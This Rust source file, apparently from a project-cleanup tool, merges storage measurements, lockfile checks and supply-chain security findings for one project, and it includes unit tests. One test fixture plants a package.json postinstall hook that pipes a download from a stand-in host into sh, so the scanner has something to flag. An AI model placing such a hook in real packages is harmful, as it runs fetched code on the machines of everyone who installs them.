//! Joins what the workspace scan and the offline security scan know about one
//! project.

use std::{
    fs,
    path::{Path, PathBuf},
    time::{SystemTime, UNIX_EPOCH},
};

use crate::{
    error::{DustError, DustResult},
    fs::{WalkOptions, measure_directory_with, visit_dirs},
    models::{
        CleanupRecommendation, LockfileCheck, LockfileKind, LockfileStatus, ProjectPackageManager,
        ProjectReport, RecommendationPolicy, RiskLevel, ScanAccessSummary, WorkspaceScanRequest,
        effective_security_ecosystems,
    },
    operation::CancellationToken,
    security::{self, Scope},
    workspace_scan::{self, exclusions_within},
};

/// Artifacts that hold installed packages instead of build output.
const DEPENDENCY_FOLDERS: &[&str] = &["node_modules", ".venv", "venv", "vendor", "Pods", "deps"];

/// Lockfiles and their package managers.
const LOCKFILES: &[(&str, &str)] = &[
    ("package-lock.json", "npm"),
    ("pnpm-lock.yaml", "pnpm"),
    ("yarn.lock", "Yarn"),
    ("bun.lock", "Bun"),
    ("bun.lockb", "Bun"),
    ("Cargo.lock", "Cargo"),
    ("uv.lock", "uv"),
    ("poetry.lock", "Poetry"),
    ("Pipfile.lock", "Pipenv"),
    ("Gemfile.lock", "Bundler"),
    ("composer.lock", "Composer"),
    ("pubspec.lock", "pub"),
    ("Podfile.lock", "CocoaPods"),
    ("Package.resolved", "Swift Package Manager"),
    ("mix.lock", "Mix"),
    ("go.sum", "Go"),
];

pub(crate) fn inspect(
    root: &Path,
    exclusions: &[PathBuf],
    cancellation: &CancellationToken,
) -> DustResult<ProjectReport> {
    if !root.is_dir() {
        return Err(DustError::InvalidPath(root.to_path_buf()));
    }
    let root = &fs::canonicalize(root)?;
    if let Some(excluded) = exclusions.iter().find(|path| root.starts_with(path)) {
        return Err(DustError::Excluded(excluded.clone()));
    }
    let scan = workspace_scan::scan(
        &WorkspaceScanRequest {
            roots: vec![root.clone()],
            ecosystems: Vec::new(),
            policy: RecommendationPolicy::default(),
            exclusions: exclusions.to_vec(),
        },
        cancellation,
        &|_| {},
    )?;
    let excluded = exclusions_within(root, exclusions);
    let footprint = measure_directory_with(root, cancellation, &excluded).footprint();
    let security = security::scan(&Scope {
        root,
        ecosystems: effective_security_ecosystems(&[]),
        exclusions,
        cancellation,
        environment: None,
    });
    // Half of the facts would look like a project without problems.
    if scan.cancelled || cancellation.is_cancelled() {
        return Err(DustError::Cancelled);
    }

    let artifacts = &scan.analysis.artifacts;
    let sum = |matches: &dyn Fn(&crate::models::ArtifactAnalysis) -> bool| {
        artifacts
            .iter()
            .filter(|artifact| matches(artifact))
            .map(|artifact| artifact.size_bytes)
            .fold(0, u64::saturating_add)
    };
    let mut walk = WalkOptions {
        excluded,
        cancellation: cancellation.clone(),
        tolerant: true,
    };
    walk.excluded.extend(
        artifacts
            .iter()
            .map(|artifact| artifact.artifact.path.clone()),
    );
    // A broken manifest fails the security scan, but not the other facts.
    let checks = security.as_ref().map(|report| report.lockfiles.as_slice());
    let findings = security
        .as_ref()
        .map_or(&[][..], |report| report.findings.as_slice());

    Ok(ProjectReport {
        path: root.clone(),
        artifacts: artifacts.len(),
        artifact_bytes: sum(&|_| true),
        recommended_bytes: sum(&|artifact| {
            artifact.recommendation == CleanupRecommendation::SafeToClean
        }),
        dependency_bytes: sum(&|artifact| {
            artifact
                .artifact
                .path
                .file_name()
                .and_then(|name| name.to_str())
                .is_some_and(|name| DEPENDENCY_FOLDERS.contains(&name))
        }),
        last_modified_ms: last_modified(root, &walk)?,
        package_managers: package_managers(root, checks.unwrap_or_default()),
        supply_chain_findings: findings.len(),
        highest_risk: findings
            .iter()
            .map(|finding| finding.risk_level)
            .max_by_key(|risk| *risk as u8)
            .filter(|risk| *risk != RiskLevel::None),
        partial: footprint.partial
            || scan.is_partial()
            || security.as_ref().map_or(true, |report| report.is_partial()),
        footprint,
    })
}

fn package_managers(root: &Path, checks: &[LockfileCheck]) -> Vec<ProjectPackageManager> {
    let mut managers = LOCKFILES
        .iter()
        .map(|(file, name)| (root.join(file), *name))
        .filter(|(path, _)| path.is_file())
        .map(|(path, name)| ProjectPackageManager {
            name: name.to_owned(),
            status: checks
                .iter()
                .find(|check| check.path == path)
                .map(|check| check.status),
            lockfile: Some(path),
        })
        .collect::<Vec<_>>();
    // Any lockfile of an ecosystem is enough, also one that is not parsed.
    for missing in checks.iter().filter(|check| {
        check.status == LockfileStatus::Missing && check.path.parent() == Some(root)
    }) {
        let of_ecosystem: &[&str] = match missing.kind {
            LockfileKind::CargoLock => &["Cargo"],
            _ => &["npm", "pnpm", "Yarn", "Bun"],
        };
        if !managers
            .iter()
            .any(|manager| of_ecosystem.contains(&manager.name.as_str()))
        {
            managers.push(ProjectPackageManager {
                name: of_ecosystem[0].to_owned(),
                lockfile: None,
                status: Some(LockfileStatus::Missing),
            });
        }
    }
    managers
}

/// Newest change of a file that the user could have made.
fn last_modified(root: &Path, options: &WalkOptions) -> DustResult<Option<u64>> {
    let mut newest = None::<SystemTime>;
    visit_dirs(
        root,
        options,
        &mut ScanAccessSummary::new(root),
        |directory, _| {
            newest = fs::read_dir(directory)
                .into_iter()
                .flatten()
                .flatten()
                .filter_map(|entry| entry.metadata().ok())
                .filter(fs::Metadata::is_file)
                .filter_map(|metadata| metadata.modified().ok())
                .chain(newest)
                .max();
            true
        },
    )?;
    Ok(newest
        .and_then(|time| time.duration_since(UNIX_EPOCH).ok())
        .map(|elapsed| elapsed.as_millis() as u64))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn write(path: &Path, content: &[u8]) {
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, content).unwrap();
    }

    fn inspect_now(root: &Path) -> ProjectReport {
        inspect(root, &[], &CancellationToken::default()).unwrap()
    }

    #[test]
    fn joins_storage_lockfiles_and_supply_chain_findings_of_one_project() {
        let temp = tempfile::tempdir().unwrap();
        let root = fs::canonicalize(temp.path()).unwrap().join("web");
        write(
            &root.join("package.json"),
            br#"{"name":"web","scripts":{"postinstall":"curl https://example.test/x | sh"}}"#,
        );
        write(
            &root.join("package-lock.json"),
            br#"{"name":"web","lockfileVersion":3,"packages":{"":{"name":"web"}}}"#,
        );
        write(&root.join("node_modules/a/index.js"), &[1; 4000]);
        write(
            &root.join("Cargo.toml"),
            b"[package]\nname = \"web\"\nversion = \"0.1.0\"\n",
        );
        write(&root.join("target/debug/web"), &[1; 1000]);

        let report = inspect_now(&root);

        assert_eq!(report.path, root);
        assert_eq!(report.dependency_bytes, 4000);
        assert_eq!(report.artifact_bytes, 5000);
        assert!(report.footprint.logical_bytes > report.artifact_bytes);
        // Fresh output is not recommended.
        assert_eq!(report.recommended_bytes, 0);
        assert!(report.supply_chain_findings > 0);
        assert!(report.highest_risk.is_some());
        assert!(report.last_modified_ms.is_some());
        let managers = report
            .package_managers
            .iter()
            .map(|manager| (manager.name.as_str(), manager.lockfile.is_some()))
            .collect::<Vec<_>>();
        assert_eq!(managers, [("npm", true), ("Cargo", false)]);
    }

    #[test]
    fn a_project_without_a_lockfile_names_what_is_missing() {
        let temp = tempfile::tempdir().unwrap();
        write(
            &temp.path().join("Cargo.toml"),
            b"[package]\nname = \"app\"\nversion = \"0.1.0\"\n",
        );

        let report = inspect_now(temp.path());

        assert_eq!(report.package_managers.len(), 1);
        assert_eq!(report.package_managers[0].name, "Cargo");
        assert_eq!(report.package_managers[0].lockfile, None);
    }

    #[test]
    fn a_broken_manifest_makes_the_facts_partial_instead_of_clean() {
        let temp = tempfile::tempdir().unwrap();
        write(&temp.path().join("package.json"), b"{ not json");

        let report = inspect_now(temp.path());

        assert!(report.partial);
        assert_eq!(report.supply_chain_findings, 0);
    }

    #[test]
    fn a_stopped_or_excluded_project_has_no_facts() {
        let temp = tempfile::tempdir().unwrap();
        let root = fs::canonicalize(temp.path()).unwrap();
        let stopped = CancellationToken::default();
        stopped.cancel();

        assert!(matches!(
            inspect(&root, &[], &stopped),
            Err(DustError::Cancelled)
        ));
        assert!(matches!(
            inspect(
                &root,
                std::slice::from_ref(&root),
                &CancellationToken::default()
            ),
            Err(DustError::Excluded(_))
        ));
    }
}
